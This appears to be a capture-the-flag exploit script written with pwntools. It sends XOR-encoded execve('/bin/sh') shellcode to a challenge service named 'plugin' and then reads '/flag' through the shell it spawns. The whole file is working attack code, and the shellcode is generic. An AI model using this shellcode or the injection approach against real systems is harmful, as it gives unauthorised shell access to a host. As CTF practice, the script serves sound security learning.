#!/usr/bin/env python3
import sys

from pwn import *

context.arch = 'amd64'
p = remote(sys.argv[1], int(sys.argv[2])) if args.REMOTE else process('./plugin')

# 23 字节 execve("/bin/sh", NULL, NULL)
sc = (
    b'\x48\x31\xf6'                              # xor rsi, rsi
    b'\x56'                                      # push rsi
    b'\x48\xbf\x2f\x62\x69\x6e\x2f\x2f\x73\x68'  # mov rdi, '//bin/sh'
    b'\x57\x54\x5f'                              # push rdi; push rsp; pop rdi
    b'\x6a\x3b\x58'                              # push 0x3b; pop rax
    b'\x99'                                      # cdq
    b'\x0f\x05'                                  # syscall
)

p.recvuntil('请粘贴插件（已编码，max 32 bytes）：'.encode())
p.sendline(xor(sc, 0x42))          # 程序会先异或 0x42 再执行
p.recvuntil('正在执行...'.encode())
p.sendline(b'cat /flag')

print(p.recvall(timeout=3).decode(errors='replace'), end='')
